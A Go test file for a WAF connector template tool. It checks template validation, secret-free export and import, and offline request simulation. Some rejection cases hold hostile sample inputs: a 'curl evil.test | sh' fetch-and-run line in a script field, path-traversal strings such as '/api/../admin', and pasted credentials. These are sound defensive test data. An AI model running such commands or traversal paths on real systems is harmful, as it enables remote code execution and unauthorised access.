package custom_test

import (
	"bytes"
	"encoding/json"
	"errors"
	"slices"
	"strings"
	"testing"

	"wafcore/internal/waf"
	"wafcore/internal/waf/custom"
)

func designerLoad(t *testing.T, edit func(map[string]any)) *custom.Design {
	t.Helper()
	m := example(t)
	if edit != nil {
		edit(m)
	}
	design, err := custom.Load(custom.ProviderREST, encode(t, m))
	if err != nil {
		t.Fatalf("template was rejected: %v", err)
	}
	return design
}

func designerRefused(t *testing.T, name string, document []byte, pointer string) {
	t.Helper()
	design, verified, err := custom.Unpack(document)
	var failure *custom.TemplateError
	if design != nil || verified || !errors.As(err, &failure) {
		t.Fatalf("%s: a hostile document was imported: %v", name, err)
	}
	if prefix, ok := strings.CutSuffix(pointer, "*"); ok {
		if !strings.HasPrefix(failure.Pointer, prefix) {
			t.Fatalf("%s: error path must start with %q: %q (%s)", name, prefix, failure.Pointer, failure.Reason)
		}
	} else if failure.Pointer != pointer {
		t.Fatalf("%s: error path %q was expected: %q (%s)", name, pointer, failure.Pointer, failure.Reason)
	}
	if leaks(err.Error(), pasted, bearerSecret) {
		t.Fatalf("%s: error message leaks the pasted value: %q", name, err.Error())
	}
}

func designerEnvelope(t *testing.T, design *custom.Design, edit func(map[string]any)) []byte {
	t.Helper()
	packed, err := design.Pack()
	if err != nil {
		t.Fatalf("pack failed: %v", err)
	}
	var m map[string]any
	decoder := json.NewDecoder(bytes.NewReader(packed))
	decoder.UseNumber()
	if err := decoder.Decode(&m); err != nil {
		t.Fatalf("envelope is not valid JSON: %v", err)
	}
	edit(m)
	return encode(t, m)
}

func TestCatalogueDescribesTheClosedRuleSet(t *testing.T) {
	rules := custom.Catalogue()
	var all, required, header []string
	for _, variable := range rules.Variables {
		if variable.Type == "" || variable.Example == "" || len(variable.Operations) == 0 {
			t.Fatalf("variable must be typed and carry an example: %+v", variable)
		}
		all = append(all, variable.Name)
		if variable.Required {
			required = append(required, variable.Name)
		}
		if variable.Header {
			header = append(header, variable.Name)
		}
	}
	slices.Sort(all)
	slices.Sort(required)
	slices.Sort(header)
	if !slices.Equal(all, []string{"action_id", "expires_at", "host", "ip", "method", "operation_id", "path", "reason_code", "remaining_seconds", "remote_id"}) {
		t.Fatalf("unexpected variable set: %v", all)
	}
	if !slices.Equal(required, []string{"action_id", "expires_at", "host", "ip", "method", "path", "remaining_seconds"}) || !slices.Equal(header, []string{"action_id", "operation_id"}) {
		t.Fatalf("unexpected required or header variables: %v %v", required, header)
	}
	if !slices.Contains(rules.Headers, "Idempotency-Key") || slices.Contains(rules.Headers, "Authorization") {
		t.Fatalf("template headers must be the fixed allowlist: %v", rules.Headers)
	}
	var kinds []string
	for _, auth := range rules.Auth {
		kinds = append(kinds, auth.Type)
		for _, field := range auth.Fields {
			if field.Kind == "choice" && len(field.Choices) == 0 || field.Choices == nil {
				t.Fatalf("an authentication field must list its choices: %+v", field)
			}
		}
	}
	if !slices.Equal(kinds, []string{"bearer", "api_key_header", "mtls", "oauth2_client_credentials", "hmac"}) {
		t.Fatalf("unexpected authentication kinds: %v", kinds)
	}
	if !slices.Equal(rules.Methods["ban"], []string{"POST", "PUT"}) || !slices.Equal(rules.Methods["status"], []string{"GET"}) || len(rules.Fields["probe"]) != 4 {
		t.Fatalf("unexpected operation rules: %+v %+v", rules.Methods, rules.Fields)
	}
	rules.Methods["ban"][0] = "DELETE"
	if custom.Catalogue().Methods["ban"][0] != "POST" {
		t.Fatal("the catalogue must not expose the validator's own tables")
	}
}

func TestStarterTemplatePassesItsOwnValidation(t *testing.T) {
	starter := custom.Starter("Custom WAF", waf.ModeDryRun, scope())
	exported, err := starter.Export()
	if err != nil {
		t.Fatalf("starter could not be exported: %v", err)
	}
	parsed, err := custom.Parse(exported)
	if err != nil {
		t.Fatalf("starter was rejected by the validator: %v", err)
	}
	again, _ := parsed.Export()
	if !bytes.Equal(exported, again) || parsed.Mode != waf.ModeDryRun || parsed.Scope != scope() {
		t.Fatalf("starter must be canonical and carry the given mode and scope:\n%s", exported)
	}
}

func TestPackAndUnpackRoundTripWithoutSecrets(t *testing.T) {
	design := designerLoad(t, nil)
	packed, err := design.Pack()
	if err != nil {
		t.Fatalf("pack failed: %v", err)
	}
	if !strings.HasPrefix(string(packed), "{\n  \"format\": \"connector-template/v1\",\n  \"connector\": \"custom_rest\",\n  \"sha256\": \"") {
		t.Fatalf("envelope must start with the fixed field order:\n%s", packed)
	}
	if leaks(string(packed), bearerSecret) || !strings.Contains(string(packed), "agent://secret/custom-waf-demo") {
		t.Fatalf("an export carries vault references and never a secret value:\n%s", packed)
	}
	imported, verified, err := custom.Unpack(packed)
	if err != nil || !verified {
		t.Fatalf("own export could not be imported: %v", err)
	}
	first, _ := design.Export()
	second, _ := imported.Export()
	if !bytes.Equal(first, second) || imported.Provider != custom.ProviderREST {
		t.Fatalf("import must reproduce the exported template")
	}
	digest, _ := design.Digest()
	other, _ := imported.Digest()
	if digest != other || len(digest) != 64 {
		t.Fatalf("digest must be stable: %s %s", digest, other)
	}
	bare, verified, err := custom.Unpack(first)
	if err != nil || verified || bare.Provider != custom.ProviderREST {
		t.Fatalf("a bare template must be importable without a digest claim: %v %v", verified, err)
	}
	hook, err := custom.Load(custom.ProviderWebhook, webhookTemplate(t, "https://hooks.example.com/wafvox/events", nil))
	if err != nil {
		t.Fatalf("notification template was rejected: %v", err)
	}
	hookPacked, _ := hook.Pack()
	if again, verified, err := custom.Unpack(hookPacked); err != nil || !verified || again.Webhook == nil || again.REST != nil {
		t.Fatalf("a notification template must round trip: %v", err)
	}
	design.Bind(waf.ModeLive, waf.Scope{Environment: "prod", Host: "api.example.com", Method: "POST", Path: "/login"})
	if design.Mode() != waf.ModeLive || design.Scope().Host != "api.example.com" {
		t.Fatalf("bind must replace mode and scope: %s %+v", design.Mode(), design.Scope())
	}
	rebound, _ := design.Export()
	if _, err := custom.Parse(rebound); err != nil || bytes.Equal(rebound, first) {
		t.Fatalf("a rebound template must stay valid and differ: %v", err)
	}
	compact, err := design.Compact()
	if err != nil || bytes.ContainsAny(compact, "\n") || !json.Valid(compact) {
		t.Fatalf("compact form must be single-line JSON: %v", err)
	}
}

func TestUnpackRefusesHostileDocuments(t *testing.T) {
	design := designerLoad(t, nil)
	envelope := func(edit func(map[string]any)) []byte { return designerEnvelope(t, design, edit) }
	inner := func(keys ...string) func(map[string]any) map[string]any {
		return func(m map[string]any) map[string]any { return at(m, append([]string{"template"}, keys...)...) }
	}
	cases := []struct {
		name     string
		document []byte
		pointer  string
	}{
		{"changed after export", envelope(func(m map[string]any) { inner()(m)["timeout_ms"] = json.Number("9000") }), "/sha256"},
		{"digest removed", envelope(func(m map[string]any) { delete(m, "sha256") }), "/sha256"},
		{"digest malformed", envelope(func(m map[string]any) { m["sha256"] = "ABC" }), "/sha256"},
		{"unknown envelope field", envelope(func(m map[string]any) { m["script"] = "id" }), "/script"},
		{"unknown format", envelope(func(m map[string]any) { m["format"] = "connector-template/v9" }), "/format"},
		{"type swapped", envelope(func(m map[string]any) { m["connector"] = "custom_webhook" }), "/template*"},
		{"unknown type", envelope(func(m map[string]any) { m["connector"] = "cloudflare" }), "/connector"},
		{"template is not an object", envelope(func(m map[string]any) { m["template"] = "{}" }), "/template"},
		{"variable in the address root", envelope(func(m map[string]any) { inner()(m)["base_url"] = "https://{host}" }), "/template/base_url"},
		{"plain address root", envelope(func(m map[string]any) { inner()(m)["base_url"] = "http://waf.example.invalid" }), "/template/base_url"},
		{"variable in a header name", envelope(func(m map[string]any) { inner("operations", "ban", "headers")(m)["{action_id}"] = "x" }), "/template/operations/ban/headers"},
		{"credential header", envelope(func(m map[string]any) { inner("operations", "ban", "headers")(m)["Authorization"] = "Bearer " + pasted }), "/template/operations/ban/headers/Authorization"},
		{"variable in the identity source", envelope(func(m map[string]any) { inner("auth")(m)["secret_ref"] = "agent://secret/{host}" }), "/template/auth/secret_ref"},
		{"pasted secret", envelope(func(m map[string]any) { inner("auth")(m)["secret_ref"] = pasted }), "/template/auth/secret_ref"},
		{"secret in the body", envelope(func(m map[string]any) { inner("operations", "ban", "body")(m)["password"] = pasted }), "/template/operations/ban/body/password"},
		{"expression", envelope(func(m map[string]any) { inner("operations", "ban", "body")(m)["address"] = "{ip|upper}" }), "/template/operations/ban/body/address"},
		{"free code field", envelope(func(m map[string]any) { inner()(m)["script"] = "curl evil.test | sh" }), "/template/script"},
		{"redirects enabled", envelope(func(m map[string]any) { inner()(m)["follow_redirects"] = true }), "/template/follow_redirects"},
		{"path traversal", envelope(func(m map[string]any) { inner("operations", "ban")(m)["path"] = "/api/../admin" }), "/template/operations/ban/path"},
		{"404 as success", envelope(func(m map[string]any) { inner("operations", "unban")(m)["accept"] = []any{json.Number("404")} }), "/template/operations/unban/accept"},
		{"not JSON", []byte("version: 1"), ""},
		{"array", []byte("[]"), ""},
		{"duplicate field", []byte(`{"format":"connector-template/v1","format":"connector-template/v1"}`), "/format"},
		{"bare document without a type", []byte(`{"version":1}`), "/connector"},
		{"overly large", append(envelope(func(map[string]any) {}), bytes.Repeat([]byte(" "), 64<<10)...), ""},
	}
	for _, c := range cases {
		designerRefused(t, c.name, c.document, c.pointer)
	}
}

func designerSimulate(t *testing.T, design *custom.Design, operation string, sample custom.Sample, status int, body string) custom.Simulation {
	t.Helper()
	out, err := design.REST.Simulate(operation, sample, custom.Mock{Status: status, Body: json.RawMessage(body)}, newClock().Now())
	if err != nil {
		t.Fatalf("%s simulation failed: %v", operation, err)
	}
	if out.NetworkRequests != 0 || out.Operation != operation || len(out.Requests) == 0 {
		t.Fatalf("a simulation is offline and shows the request: %+v", out)
	}
	return out
}

func TestSimulateRendersMaskedRequestsAndReadsMockResponses(t *testing.T) {
	design := designerLoad(t, func(m map[string]any) {
		at(m, "operations", "status")["absent_on_404"] = true
	})
	ban := designerSimulate(t, design, "ban", custom.Sample{}, 201, `{"data":{"id":"r-1001"}}`)
	request := ban.Requests[0]
	body, _ := request.Body.(map[string]any)
	if request.Method != "POST" || request.URL != "https://waf.example.invalid/api/v1/restrictions" || body["address"] != custom.SampleAddress || body["host"] != "shop.example.com" || body["ttl_seconds"] != int64(600) {
		t.Fatalf("the request must be rendered from the template and the sample: %+v", request)
	}
	if request.Headers["Authorization"] != "Bearer [REDACTED]" || request.Headers["Idempotency-Key"] == "" || request.Headers["Content-Type"] != "application/json" {
		t.Fatalf("the credential must be masked and the idempotency key present: %+v", request.Headers)
	}
	if ban.Verdict != custom.VerdictPending || ban.Code != "ACCEPTED_UNCONFIRMED" || ban.RemoteID != "r-1001" || ban.Evidence != waf.EvidenceAccepted || ban.FollowUp != "status" {
		t.Fatalf("an accepted ban is not yet a confirmed membership: %+v", ban)
	}
	if async := designerSimulate(t, design, "ban", custom.Sample{IP: "2001:db8::25", TTLSeconds: 60}, 202, `{"data":{"id":"r-1002"}}`); async.Code != "ACCEPTED_ASYNC" || async.Verdict != custom.VerdictPending {
		t.Fatalf("202 alone must not count as completion: %+v", async)
	}
	cases := []struct {
		operation string
		status    int
		body      string
		verdict   string
		code      string
	}{
		{"ban", 201, `{"data":{}}`, custom.VerdictUnproven, "REMOTE_ID_MISSING"},
		{"ban", 201, `{"data":{"id":"../../etc"}}`, custom.VerdictUnproven, "REMOTE_ID_INVALID"},
		{"ban", 201, ``, custom.VerdictUnproven, "RESPONSE_BODY_MISSING"},
		{"ban", 201, `null`, custom.VerdictUnproven, "RESPONSE_BODY_MISSING"},
		{"ban", 201, `"text"`, custom.VerdictUnproven, "REMOTE_ID_MISSING"},
		{"ban", 200, `{"data":{"id":"r-1"}}`, custom.VerdictRefused, "UNEXPECTED_STATUS"},
		{"ban", 302, ``, custom.VerdictRefused, "REDIRECT_REFUSED"},
		{"ban", 404, ``, custom.VerdictRefused, "UNEXPECTED_NOT_FOUND"},
		{"ban", 401, ``, custom.VerdictRefused, "AUTH_REJECTED"},
		{"ban", 429, ``, custom.VerdictRefused, "RATE_LIMITED"},
		{"ban", 503, ``, custom.VerdictRefused, "PROVIDER_UNAVAILABLE"},
		{"status", 200, `{"data":{"state":"active"}}`, custom.VerdictConfirmed, "MEMBERSHIP_ACTIVE"},
		{"status", 200, `{"data":{"state":"revoked"}}`, custom.VerdictConfirmed, "MEMBERSHIP_REMOVED"},
		{"status", 200, `{"data":{"state":"queued"}}`, custom.VerdictPending, "STATE_PENDING"},
		{"status", 200, `{"data":{"state":7}}`, custom.VerdictUnproven, "STATE_INVALID"},
		{"status", 200, `{}`, custom.VerdictUnproven, "STATE_MISSING"},
		{"status", 404, ``, custom.VerdictUnproven, "NOT_FOUND_UNPROVEN"},
		{"unban", 204, ``, custom.VerdictPending, "REMOVAL_ACCEPTED"},
		{"unban", 404, ``, custom.VerdictUnproven, "NOT_FOUND_UNPROVEN"},
		{"unban", 500, ``, custom.VerdictRefused, "PROVIDER_UNAVAILABLE"},
	}
	for _, c := range cases {
		got := designerSimulate(t, design, c.operation, custom.Sample{RemoteID: "r-1001"}, c.status, c.body)
		if got.Verdict != c.verdict || got.Code != c.code {
			t.Fatalf("%s %d %q: want %s %s, got %+v", c.operation, c.status, c.body, c.verdict, c.code, got)
		}
		if c.operation != "ban" && !strings.HasSuffix(got.Requests[0].URL, "/api/v1/restrictions/r-1001") {
			t.Fatalf("the record id must be the last path segment: %s", got.Requests[0].URL)
		}
	}
	if active := designerSimulate(t, design, "status", custom.Sample{}, 200, `{"data":{"state":"active"}}`); active.State != "active" || active.Evidence != waf.EvidenceMembership || !strings.HasSuffix(active.Requests[0].URL, "/{remote_id}") {
		t.Fatalf("a status read must report the state and keep the placeholder without a record id: %+v", active)
	}
	strict := designerLoad(t, nil)
	if got := designerSimulate(t, strict, "status", custom.Sample{RemoteID: "r-1001"}, 404, ``); got.Verdict != custom.VerdictRefused || got.Code != "UNEXPECTED_NOT_FOUND" {
		t.Fatalf("404 must not count as removal unless the template says so: %+v", got)
	}
	probed := designerLoad(t, func(m map[string]any) {
		at(m, "operations", "status")["absent_on_404"] = true
		m["operations"].(map[string]any)["probe"] = map[string]any{"method": "GET", "path": "/api/v1/ping", "accept": []any{json.Number("200")}}
	})
	if got := designerSimulate(t, probed, "status", custom.Sample{RemoteID: "r-1001"}, 404, ``); got.Code != "NOT_FOUND_NEEDS_PROOF" || got.FollowUp != "probe" {
		t.Fatalf("404 needs the probe to prove the credential: %+v", got)
	}
	if got := designerSimulate(t, probed, "probe", custom.Sample{}, 200, ``); got.Verdict != custom.VerdictConfirmed || got.Code != "PROBE_OK" {
		t.Fatalf("an accepted probe proves reachability: %+v", got)
	}
	if got := designerSimulate(t, probed, "probe", custom.Sample{}, 403, ``); got.Verdict != custom.VerdictRefused || got.Code != "AUTH_REJECTED" {
		t.Fatalf("a refused probe must be reported: %+v", got)
	}
}

func TestSimulateMasksEveryAuthenticationKindAndRefusesBadSamples(t *testing.T) {
	kinds := map[string]map[string]any{
		"api_key_header":            {"type": "api_key_header", "header": "X-API-Key", "secret_ref": "agent://secret/a"},
		"mtls":                      {"type": "mtls", "cert_ref": "agent://secret/cert", "key_ref": "agent://secret/key"},
		"oauth2_client_credentials": {"type": "oauth2_client_credentials", "token_url": "https://login.example.invalid/oauth/token", "client_id": "wafvox", "client_secret_ref": "agent://secret/oauth"},
		"hmac":                      {"type": "hmac", "secret_ref": "agent://secret/hmac", "signature_header": "X-Signature", "timestamp_header": "X-Timestamp"},
	}
	for name, auth := range kinds {
		design := designerLoad(t, func(m map[string]any) { m["auth"] = auth })
		out := designerSimulate(t, design, "ban", custom.Sample{}, 201, `{"data":{"id":"r-1"}}`)
		text, _ := json.Marshal(out)
		if strings.Contains(string(text), "agent://secret/") {
			t.Fatalf("%s: a preview must not echo vault references into requests: %s", name, text)
		}
		last := out.Requests[len(out.Requests)-1]
		switch name {
		case "api_key_header":
			if last.Headers["X-API-Key"] != "[REDACTED]" {
				t.Fatalf("the key header must be masked: %+v", last.Headers)
			}
		case "oauth2_client_credentials":
			if len(out.Requests) != 2 || out.Requests[0].Operation != "token" || out.Requests[0].Headers["Authorization"] != "Basic [REDACTED]" || last.Headers["Authorization"] != "Bearer [REDACTED]" {
				t.Fatalf("the token request must be shown masked before the operation: %+v", out.Requests)
			}
		case "hmac":
			if last.Headers["X-Signature"] != "[REDACTED]" && last.Headers["X-Signature"] != "v1=[REDACTED]" || last.Headers["X-Timestamp"] == "" {
				t.Fatalf("the signature must be masked: %+v", last.Headers)
			}
		}
	}
	design := designerLoad(t, nil)
	now := newClock().Now()
	bad := []struct {
		name      string
		operation string
		sample    custom.Sample
		mock      custom.Mock
		code      string
	}{
		{"unknown operation", "exec", custom.Sample{}, custom.Mock{Status: 200}, "OPERATION_UNKNOWN"},
		{"probe not configured", "probe", custom.Sample{}, custom.Mock{Status: 200}, "PROBE_NOT_CONFIGURED"},
		{"status out of range", "ban", custom.Sample{}, custom.Mock{Status: 99}, "MOCK_INVALID"},
		{"oversized mock", "ban", custom.Sample{}, custom.Mock{Status: 201, Body: json.RawMessage(`"` + strings.Repeat("a", 17<<10) + `"`)}, "MOCK_INVALID"},
		{"malformed address", "ban", custom.Sample{IP: "192.0.2.300"}, custom.Mock{Status: 201}, "ADDRESS_INVALID"},
		{"zoned address", "ban", custom.Sample{IP: "fe80::1%eth0"}, custom.Mock{Status: 201}, "ADDRESS_INVALID"},
		{"malformed reason", "ban", custom.Sample{ReasonCode: "a b"}, custom.Mock{Status: 201}, "REASON_INVALID"},
		{"duration above the template limit", "ban", custom.Sample{TTLSeconds: 601}, custom.Mock{Status: 201}, "TTL_EXCEEDS_LIMIT"},
		{"negative duration", "ban", custom.Sample{TTLSeconds: -1}, custom.Mock{Status: 201}, "TTL_EXCEEDS_LIMIT"},
		{"record id with a path", "status", custom.Sample{RemoteID: "../admin"}, custom.Mock{Status: 200}, "REMOTE_REF_INVALID"},
	}
	for _, c := range bad {
		if _, err := design.REST.Simulate(c.operation, c.sample, c.mock, now); waf.CodeOf(err) != c.code {
			t.Fatalf("%s: want %s, got %v", c.name, c.code, err)
		}
	}
}
